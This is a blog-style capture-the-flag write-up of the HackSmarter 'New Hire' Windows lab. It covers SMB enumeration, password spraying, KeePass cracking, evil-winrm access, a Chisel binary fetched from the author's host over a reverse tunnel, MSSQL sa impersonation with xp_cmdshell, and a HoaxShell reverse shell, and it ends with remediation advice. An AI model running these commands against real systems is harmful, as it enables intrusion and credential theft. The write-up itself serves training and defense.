+++
date = '2026-12-14T19:32:26+03:00'
draft = false
title = 'New Hire — HackSmarter'
tags = ["HackSmarter", "Windows", "Easy", "SMB", "Password Spraying", "KeePass", "John the Ripper", "WinRM", "Chisel", "MSSQL", "Impersonation", "xp_cmdshell", "Lateral Movement", "CTF Writeup"]
feature = 'feature.png'
showTableOfContents = true
+++

## Overview

New Hire is an easy HackSmarter lab and a hosted version of the OSCP-LK machine set. It chains together enumeration, credential reuse, and privilege escalation on a Windows Server 2022 host at 10.1.97.219. I started with anonymous SMB access to an HR share, where onboarding documents revealed the username format and a temporary password. A password spray identified two accounts that had never changed that password; one of them could read an IT share containing a KeePass database. Cracking the database gave me WinRM access as `fred.green`, and from there I found an internal MSSQL service, tunneled it with Chisel, escalated to `dbo` through login impersonation, ran commands with `xp_cmdshell`, and finally recovered credentials from an `ssh.lnk` shortcut to reach a sysadmin context.

## Step 1: Reconnaissance and Enumeration

I ran a full port scan against the target (10.1.97.219) to map the exposed services.

```
nmap -sV -sC -p- 10.1.97.219
```

```
PORT     STATE SERVICE       REASON          VERSION
135/tcp  open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp  open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
445/tcp  open  microsoft-ds? syn-ack ttl 126
3389/tcp open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
|_ssl-date: 2026-12-14T08:05:23+00:00; +5s from scanner time.
| ssl-cert: Subject: commonName=WIN-0MTGMLVOBBO
| Issuer: commonName=WIN-0MTGMLVOBBO
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-08-29T19:25:58
| Not valid after:  2027-02-28T19:25:58
| MD5:     c39e d38e 37eb 4466 089b 4795 fc90 dabc
| SHA-1:   f207 146c 2797 cc64 6189 fc58 07ff 3823 bea7 06db
| SHA-256: ed2f d5f1 fb1b 1193 7e3c 008f b5b4 2c2f f69d 2f7c 0e52 31d3 c135 7415 d799 3806
| -----BEGIN CERTIFICATE-----
| MIIC4jCCAcqgAwIBAgIQM2WaS7IG0JRNzqygLJly1zANBgkqhkiG9w0BAQsFADAa
| MRgwFgYDVQQDEw9XSU4tME1UR01MVk9CQk8wHhcNMjYwODI5MTkyNTU4WhcNMjcw
| MjI4MTkyNTU4WjAaMRgwFgYDVQQDEw9XSU4tME1UR01MVk9CQk8wggEiMA0GCSqG
| SIb3DQEBAQUAA4IBDwAwggEKAoIBAQDHvX2Pg0upmN5uiRYQyHfuTPPWPxt6yK2d
| f2Z+ClYMm/vZ+rgKrLOcfFl5L6hRZmhULfo/haWGZZ9mFdQCdLfEOW9S6lQ+hODu
| VOkDVXYclVF8SJQzQybrRocWDb8CTI1oJOMSo5870XItvaAKSCHtbFnOWBI9nivr
| wSDrcFFu/DR97QbUPBdjQp84CWmV7cmCX5dTubvFxRN2fur4gE0zH37qEgOlYtTU
| czLhtFesvsRa5mJsVeXT8yUf/uA98iKNH1geFo9GxBXUVxuHH9br/aJmkk0K1dcP
| M9EVU3SUQoF7p/TnbBV/DyFERycjK9vOKbWLV2C2w/DNunYsqYGtAgMBAAGjJDAi
| MBMGA1UdJQQMMAoGCCsGAQUFBwMBMAsGA1uDDwQEAwIEMDANBgkqhkiG9w0BAQsF
| AAOCAQEAQAlzR737ucY37+9owMbk/CBCyre6OcW/3vKL8O8vQccr2I5ONZqr9grJ
| tDU45PxkztLJ4Qpc/T8Kxu6isono5gPVIJo8g1rGmwQ+RBTeVEejoPcBMxoff9Yl
| B3zOOVRXp9Tz4aiBAVNor6Rv07KAzb51TbYu+XZxlue/meBv2ZBP3q/HbQYMu9Ou
| gC26QHQrOfy/u2NenqQr2EtPLASqVlKmiIQTUvSKpXzn6GampLCFO+mmDRWITj6m
| YDa3c90zDNw5lLhClnyFf4eRcXNfjxI/hkyZ0Kl8xwxtix9RGXU+1dGLFYVxmv29
| T/5fe5K1nkZ+XQynyDEsUe2X+UH33g==
|_-----END CERTIFICATE-----
| rdp-ntlm-info:
|   Target_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Domain_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Computer_Name: WIN-0MTGMLVOBBO
|   DNS_Domain_Name: WIN-0MTGMLVOBBO
|   DNS_Computer_Name: WIN-0MTGMLVOBBO
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-14T08:05:04+00:00
5985/tcp open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
```

**Key Findings:**

- SMB (445), RPC (135), RDP (3389), and WinRM (5985) were open.
- The host was `WIN-0MTGMLVOBBO`, running Windows Server 2022 (Build 20348).
- No database ports appeared in the external scan, which mattered later.

### SMB Enumeration

I checked for anonymous/null session access and found that the `HR` share was readable without credentials.

```
nxc smb 10.1.97.219 -u anonymous -p ''
```

![](hr-share-access.png)

I connected to the share and listed its contents.

```
smbclient //10.1.97.219/HR -U anonymous
```

Inside I found `New_Employees.pdf` and `employees.eml`, two files that looked relevant to user onboarding.

![](hr-share-files.png)

The email described new accounts and a temporary password, along with a note that each employee had to change it after their first login. The message also disclosed two usernames, `fred.green` and `lynda.smith`, which established the `firstname.lastname` username format.

```
cat employees.eml
From: Fred Green <fred.green@megacorp.com>
To: Lynda Smith <lynda.smith@megacorp.com>
Subject: Employees
Date: Thu, 21 May 2026 10:15:00 -0600
MIME-Version: 1.0
Content-Type: text/plain; charset="UTF-8"
Content-Transfer-Encoding: 7bit

Accounts for new employees have been set up, temporary password is <REDACTED>

They will have to change the password once they login.
```

I opened the PDF and recovered the names of four new hires.

![](new-employees-pdf.png)

I built a username list from those names using the discovered format, then sprayed the temporary password across them. I filtered out the noisy `Guest` responses to keep the results readable.

```
nxc smb 10.1.97.219 -u names.txt -p '<REDACTED>' --continue-on-success | grep -v 'Guest'
```

![](password-spray.png)

Two accounts had not changed the temporary password: `tim.torner` and `jose.castillo`.

## Step 2: Initial Access

Because `tim.torner` was part of the help desk, I checked whether that account could reach the `IT` share.

```
nxc smb 10.1.97.219 -u tim.torner -p '<REDACTED>' --shares
```

![](tim-torner-shares.png)

The user had read access, so I connected and looked around.

```
smbclient //10.1.97.219/IT -U tim.torner
```

![](it-share-access.png)

I found `Database.kdb`, a KeePass 1.x password database with 6 groups and 6 entries using 600,000 key transformation rounds. Since it was password protected, I extracted the hash for offline cracking.

```
file Database.kdb
Database.kdb: Keepass password database 1.x KDB, 6 groups, 6 entries, 600000 key transformation rounds

keepass2john Database.kdb > keypas-hash
```

![](keepass-hash.png)

I cracked the master password with **John the Ripper**, imported the database into KeePassXC, and recovered a password for `fred.green` plus two more entries.

![](keepass-recovered-passwords.png)

I validated the recovered password against WinRM and got a `Pwn3d!` result.

```
nxc winrm 10.1.97.219 -u fred.green -p '<REDACTED>'
```

![](winrm-credentials.png)

I then opened an interactive session with **Evil-WinRM**.

```
evil-winrm -i 10.1.97.219 -u fred.green -p '<REDACTED>'
```

![](evil-winrm.png)

## Step 3: Internal Service Discovery and Tunneling

Once inside, I ran `netstat -ano` to see which ports were actually listening on the host.

```
*Evil-WinRM* PS C:\Users\fred.green\Documents> netstat -ano
```

```
  Proto  Local Address          Foreign Address        State           PID
  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       904
  TCP    0.0.0.0:445            0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:1433           0.0.0.0:0              LISTENING       3240
  TCP    0.0.0.0:3389           0.0.0.0:0              LISTENING       432
  TCP    0.0.0.0:5985           0.0.0.0:0              LISTENING       4
  TCP    0.0.0.0:47001          0.0.0.0:0              LISTENING       4
  TCP    10.1.97.219:139        0.0.0.0:0              LISTENING       4
  TCP    [::]:1433              [::]:0                 LISTENING       3240
  UDP    0.0.0.0:1434           *:*                                    2636
```

![](netstat-ports.png)

Port 1433 was listening locally but had not shown up in my external scan, which pointed to an internal MSSQL instance. I confirmed the service was installed.

![](mssql-installed.png)

To reach it, I hosted the Chisel binary on my machine and downloaded it onto the target with PowerShell.

```
python3 -m http.server
```

![](http-server.png)

```
iwr -Uri "http://<my-ip>:8000/Chisel.exe" -OutFile Chisel.exe
```

![](chisel-downloaded.png)

I started a reverse Chisel server locally and connected from the target, forwarding my port 1433 to the host's own 1433.

```
chisel server -p 4444 --reverse
```

![](chisel-server.png)

```
.\chisel.exe client <my-ip>:4444 R:1433:127.0.0.1:1433
```

![](chisel-tunnel.png)

I connected to the database through the tunnel using the recovered `fred.green` credentials and Windows authentication.

```
impacket-mssqlclient fred.green:'<REDACTED>'@127.0.0.1 -port 1433 -windows-auth
```

![](mssqlclient-access.png)

## Step 4: SQL Server Privilege Escalation

I enumerated which logins I could impersonate.

```
enum_impersonate
```

![](enum-impersonate.png)

The `sa` login was available, so I executed `exec_as_login sa` and confirmed with `SELECT USER_NAME();` that I had escalated to `dbo`.

![](exec-as-login-sa.png)

With database owner rights, I enabled `xp_cmdshell` and confirmed that operating system commands executed.

```
enable_xp_cmdshell
```

![](xp-cmdshell.png)

I set up a reverse shell to catch the command execution.

## Step 5: Lateral Movement

I used **HoaxShell** to listen for the callback and caught the shell, then stabilized it.

```
hoaxshell -s <my-ip>
```

![](hoaxshell.png)

![](stabilized-shell.png)

The resulting session ran with sysadmin privileges.

![](sysadmin-access.png)

While browsing the user's Documents folder, I found an `ssh.lnk` shortcut that looked promising.

![](ssh-lnk-file.png)

I exfiltrated and downloaded the shortcut to my machine.

![](lnk-exfiltration.png)

![](lnk-download.png)

I parsed the shortcut with `lnkinfo`, which exposed embedded credentials.

```
lnkinfo ssh.lnk
```

![](lnkinfo.png)

I tested those credentials and confirmed sysadmin access.

![](credential-test.png)

![](sysadmin-credentials.png)

## Conclusion

This lab combined several small mistakes into a full compromise of the target:

1. Anonymous SMB access exposed HR onboarding documents containing the username format and a temporary password.
2. Password spraying found two accounts that had never changed that password.
3. One of those accounts could read an IT share holding a KeePass database whose master password I cracked.
4. The recovered credentials granted WinRM access as `fred.green`.
5. An internal MSSQL service was exposed through a Chisel tunnel.
6. Login impersonation to `sa` and `xp_cmdshell` gave me command execution as sysadmin.
7. An `ssh.lnk` shortcut leaked credentials that confirmed sysadmin access.

To secure the environment, the following remediations are recommended:

- **Disable anonymous SMB access** and null sessions across all shares.
- **Force a password change on first login** and issue unique, strong temporary passwords.
- **Apply least privilege to file shares**, especially those containing credential material, and separate HR and IT data.
- **Protect password databases** with strong master passwords and limit who can read them.
- **Restrict WinRM** to authorized management hosts and monitor for interactive sessions from standard accounts.
- **Remove internal-only services** from general-purpose hosts, patch SQL Server, and disable `xp_cmdshell` and unnecessary impersonation rights.
- **Audit shortcut files** for embedded credentials and avoid storing secrets in `.lnk` targets.
